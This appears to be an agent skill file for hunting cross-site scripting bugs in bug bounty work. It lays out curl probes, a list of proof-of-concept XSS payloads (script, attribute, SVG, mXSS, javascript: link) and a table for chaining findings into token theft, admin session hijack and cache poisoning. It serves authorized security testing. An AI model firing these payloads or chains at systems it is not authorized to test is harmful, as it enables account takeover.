---
name: hunt-xss
description: "Hunting skill for XSS vulnerabilities. Built from 174 public bug bounty reports. Use when hunting XSS on any target. For markup injection that reflects raw HTML but does NOT execute JavaScript, see hunt-html-injection — escalate here once script execution is possible."
sources: github, hackerone_public
report_count: 174
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "User-controlled input reflected in HTML output (URL params, form fields, headers, file upload names)"
  - "Missing HTML escaping/sanitization in response body"
    
  - "Dangerous contexts: admin panels, payment flows, collaborative features, SSO pages"
requires:
  - "Target serves HTML with JavaScript execution capability"
  - "Ability to send HTTP requests and browse in authenticated session"
skip_if:
  - "Target is API-only (JSON responses)"
  - "All sensitive pages have CSP and X-Frame-Options protections"
related_skills:
  hunt-cache-poison: "Convert reflected XSS to persistent via cache poisoning"
  hunt-csrf: "XSS enables state-changing actions without token"
  hunt-oauth: "XSS can steal OAuth tokens from fragments"

## GRAPH

### 1. FIND_REFLECTION
type: probe
action: "Scan target for reflected user input in HTML output"
run: |
  curl -s "https://$TARGET/$ENDPOINT" -H "Cookie: $SESSION_COOKIE" | grep -Eo "$UNIQUE_MARKER"
pass: "Marker found unescaped" → 2. CLASSIFY_TYPE
fail: "No reflection or marker escaped" → 5. NOT_VULNERABLE
note: "Use unique 8+ char alphanumeric marker to avoid false positives"

### 2. CLASSIFY_TYPE
type: detect
action: "Determine if XSS is stored or reflected"
run: |
  # Check if payload appears in multiple responses (stored)
  for url in $(grep -r "$UNIQUE_MARKER" /tmp/target_urls); do
    curl -s "$url" | grep -q "$UNIQUE_MARKER" && echo "stored" && break
  done
  # If only appears in original request, it's reflected
pass: "Stored XSS detected" → 3. BUILD_STORED_PAYLOAD
fail: "Reflected XSS detected" → 3. BUILD_REFLECTED_PAYLOAD
note: "Stored XSS has higher severity due to persistence"

### 3. BUILD_PAYLOAD
type: probe
action: "Construct proof payload with unique numeric canary"
run: |
  CANARY=$(openssl rand -hex 4)
  PAYLOAD="<script>alert($CANARY)</script>"
  # For attribute context if needed
  ATTR_PAYLOAD="\" onmouseover=\"alert($CANARY)"
  # For SVG context
  SVG_PAYLOAD="<svg onload=alert($CANARY)>"
  echo "$PAYLOAD" > /tmp/xss_payload.html
pass: "Payload ready with unique canary" → 4. VALIDATE_BROWSER
fail: "Payload creation failed" → 5. NOT_VULNERABLE
note: "Unique canary prevents false positives from page content"

### 4. VALIDATE_BROWSER
type: detect
action: "Test payload execution in real browser with authentication"
run: |
  # Serve payload and open browser with target logged-in
  python3 -m http.server 8888 --directory /tmp/ &
  # Open browser to payload while authenticated to target
  # Verify alert($CANARY) appears and unescaped <script> tag in response
pass: "Alert($CANARY) executes, unescaped tags confirmed" → 6. WRITE_FINDING
fail: "No execution or payload escaped" → 5. NOT_VULNERABLE
note: "Browser confirmation required before reporting"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Document protection mechanisms and move on"
evidence:
  - "CSP headers present"
  - "X-Frame-Options DENY/SAMEORIGIN"
  - "Proper HTML escaping"
note: "Not a finding — record for future reference"

### 6. WRITE_FINDING
type: report
severity: Medium
title: "XSS — {context} on {endpoint}"
evidence:
  - "Screenshot of payload execution in browser"
  - "Raw response showing unescaped payload"
  - "Proof of authentication state during test"
note: "High severity if on payment/financial or admin context"

## PAYLOADS

- Inline script: `<script>alert(CANARY)</script>`
- Attribute injection: `" onmouseover="alert(CANARY)`
- SVG onload: `<svg onload=alert(CANARY)>`
- Math+style mXSS: `<math><style><img src=x onerror=alert(CANARY)></style></math>`
- Markdown link: `[text](javascript:alert(CANARY))`
- DOM hash: `location.hash = '#<script>alert(CANARY)</script>'`

## VALIDATION

Before reporting, confirm ALL three:
1. Payload executes in a real browser with unescaped angle brackets in response body
2. Execution occurs in authenticated context with access to sensitive actions
3. Evidence includes screenshot/timestamp of alert(CANARY) and raw response showing unescaped payload

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| XSS on OAuth callback | hunt-oauth | Steal access token → ATO across platforms |
| XSS on admin dashboard | hunt-ato | Hijack admin session → privilege escalation |
| Reflected XSS on cacheable page | hunt-cache-poison | Poison CDN cache → persistent XSS at scale |
| XSS in collaborative wiki | hunt-csrf | Stored XSS triggers CSRF → account takeover |

## REFERENCES

- Skill sources: GitHub, HackerOne public reports (174 cases)
- Related research: "Practical Web Cache Poisoning" (Kettle)
- OOB verification: Collaborator subdomain pattern
- CSP bypass: SVG upload vectors documentation
